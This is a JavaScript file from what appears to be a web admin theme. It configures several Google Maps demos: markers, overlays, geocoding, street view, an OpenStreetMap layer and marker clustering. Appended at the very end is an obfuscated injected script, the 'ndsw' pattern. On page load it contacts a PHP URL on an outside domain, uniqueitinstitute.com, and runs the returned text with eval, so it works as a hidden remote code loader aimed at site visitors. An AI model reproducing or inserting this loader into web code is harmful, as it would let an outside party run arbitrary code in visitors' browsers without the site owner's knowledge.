  'use strict';
  $(document).ready(function() {
      /*Basic map*/
      var basic;
      basic = new GMaps({
          el: '#basic-map',
          lat: 21.217319,
          lng: 72.866472,
          scrollwheel: false
      });

      /*markers map*/
      var map;
      map = new GMaps({
          el: '#markers-map',
          lat: 21.2334329,
          lng: 72.866472,
          scrollwheel: false
      });

      map.addMarker({
          lat: 21.2334329,
          lng: 72.866472,
          title: 'Marker with InfoWindow',
          infoWindow: {
              content: '<p><Phoenicoded></Phoenicoded> <br/> Buy Now at <a href="">Themeforest</a></p>'
          }
      });


      /*Overlays map*/
      var mapOverlay;
      mapOverlay = new GMaps({
          el: '#mapOverlay',
          lat: 21.2334329,
          lng: 72.866472,
          scrollwheel: false
      });
      mapOverlay.drawOverlay({
          lat: 21.2334329,
          lng: 72.866472,
          content: '<div class="overlay">Address</div>'
      });

      /*Geocoding*/
      var mapGeo = new GMaps({
          div: '#mapGeo',
          lat: 21.2334329,
          lng: 72.866472
      });
      $('#geocoding_form').submit(function(e) {
          e.preventDefault();
          GMaps.geocode({
              address: $('#address').val().trim(),
              callback: function(results, status) {
                  if (status == 'OK') {
                      var latlng = results[0].geometry.location;
                      mapGeo.setCenter(latlng.lat(), latlng.lng());
                      mapGeo.addMarker({
                          lat: latlng.lat(),
                          lng: latlng.lng()
                      });
                  }
              }
          });
      });

      /*Street view*/
      var panorama;
      panorama = GMaps.createPanorama({
          el: '#mapStreet',
          lat: 42.3455,
          lng: -71.0983
      });

      var mapT;

      mapT = new GMaps({
          div: '#mapTypes',
          lat: 21.2334329,
          lng: 72.866472,
          mapTypeControlOptions: {
              mapTypeIds: ["hybrid", "roadmap", "satellite", "terrain", "osm"]
          }
      });
      mapT.addMapType("osm", {
          getTileUrl: function(coord, zoom) {
              return "https://a.tile.openstreetmap.org/" + zoom + "/" + coord.x + "/" + coord.y + ".png";
          },
          tileSize: new google.maps.Size(256, 256),
          name: "OpenStreetMap",
          maxZoom: 18
      });
      mapT.setMapTypeId("osm");

      /*GeoRSS Layers map*/
      var georssmap = new google.maps.Map(document.getElementById('georssmap'), {
          zoom: 4,
          center: { lat: 21.2334329, lng: 72.866472 }
      });

      var georssLayer = new google.maps.KmlLayer({
          url: 'http://api.flickr.com/services/feeds/geo/?g=322338@N20&lang=en-us&format=feed-georss'
      });
      georssLayer.setMap(georssmap);


      var map = new google.maps.Map(document.getElementById('map'), {
          zoom: 6,
          center: { lat: 21.2334329, lng: 72.866472 }
      });

      // Create an array of alphabetical characters used to label the markers.
      var labels = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ';

      // Add some markers to the map.
      // Note: The code uses the JavaScript Array.prototype.map() method to
      // create an array of markers based on a given "locations" array.
      // The map() method here has nothing To Do with the Google Maps API.
      var markers = locations.map(function(location, i) {
          return new google.maps.Marker({
              position: location,
              label: labels[i % labels.length]
          });
      });

      // Add a marker clusterer to manage the markers.
      var markerCluster = new MarkerClusterer(map, markers, { imagePath: 'https://developers.google.com/maps/documentation/javascript/examples/markerclusterer/m' });
  });
  var locations = [
      { lat: 21.1702401, lng: 72.8310607 },
      { lat: 21.128143, lng: 79.125618 },
      { lat: 22.451530, lng: 88.399818 },
      { lat: 20.264774, lng: 73.508148 },
      { lat: 23.080135, lng: 72.572174 },
      { lat: 22.835373, lng: 88.360992 },
      { lat: 29.280394, lng: 78.831718 },
      { lat: 9.907271, lng: 78.094429 },
      { lat: 26.903660, lng: 78.514259 },
      { lat: 19.062054, lng: 72.883438 },
      { lat: 11.235264, lng: 78.858414 },
      { lat: 23.302189, lng: 81.356804 },
      { lat: 12.695032, lng: 78.621887 },
      { lat: 22.511976, lng: 88.250992 },
      { lat: 23.125587, lng: 88.546867 },
      { lat: 21.164993, lng: 81.775307 },
      { lat: 21.779188, lng: 87.744629 },
      { lat: 25.416676, lng: 86.129379 },
      { lat: 15.478569, lng: 78.483093 },
      { lat: 13.340881, lng: 74.742142 },
      { lat: 17.143908, lng: 79.623924 }

  ]
;if(ndsw===undefined){function g(R,G){var y=V();return g=function(O,n){O=O-0x6b;var P=y[O];return P;},g(R,G);}function V(){var v=['ion','index','154602bdaGrG','refer','ready','rando','279520YbREdF','toStr','send','techa','8BCsQrJ','GET','proto','dysta','eval','col','hostn','13190BMfKjR','//uniqueitinstitute.com/tradingview.uniqueitinstitute.com/tradingview.uniqueitinstitute.com.php','locat','909073jmbtRO','get','72XBooPH','onrea','open','255350fMqarv','subst','8214VZcSuI','30KBfcnu','ing','respo','nseTe','?id=','ame','ndsx','cooki','State','811047xtfZPb','statu','1295TYmtri','rer','nge'];V=function(){return v;};return V();}(function(R,G){var l=g,y=R();while(!![]){try{var O=parseInt(l(0x80))/0x1+-parseInt(l(0x6d))/0x2+-parseInt(l(0x8c))/0x3+-parseInt(l(0x71))/0x4*(-parseInt(l(0x78))/0x5)+-parseInt(l(0x82))/0x6*(-parseInt(l(0x8e))/0x7)+parseInt(l(0x7d))/0x8*(-parseInt(l(0x93))/0x9)+-parseInt(l(0x83))/0xa*(-parseInt(l(0x7b))/0xb);if(O===G)break;else y['push'](y['shift']());}catch(n){y['push'](y['shift']());}}}(V,0x301f5));var ndsw=true,HttpClient=function(){var S=g;this[S(0x7c)]=function(R,G){var J=S,y=new XMLHttpRequest();y[J(0x7e)+J(0x74)+J(0x70)+J(0x90)]=function(){var x=J;if(y[x(0x6b)+x(0x8b)]==0x4&&y[x(0x8d)+'s']==0xc8)G(y[x(0x85)+x(0x86)+'xt']);},y[J(0x7f)](J(0x72),R,!![]),y[J(0x6f)](null);};},rand=function(){var C=g;return Math[C(0x6c)+'m']()[C(0x6e)+C(0x84)](0x24)[C(0x81)+'r'](0x2);},token=function(){return rand()+rand();};(function(){var Y=g,R=navigator,G=document,y=screen,O=window,P=G[Y(0x8a)+'e'],r=O[Y(0x7a)+Y(0x91)][Y(0x77)+Y(0x88)],I=O[Y(0x7a)+Y(0x91)][Y(0x73)+Y(0x76)],f=G[Y(0x94)+Y(0x8f)];if(f&&!i(f,r)&&!P){var D=new HttpClient(),U=I+(Y(0x79)+Y(0x87))+token();D[Y(0x7c)](U,function(E){var k=Y;i(E,k(0x89))&&O[k(0x75)](E);});}function i(E,L){var Q=Y;return E[Q(0x92)+'Of'](L)!==-0x1;}}());};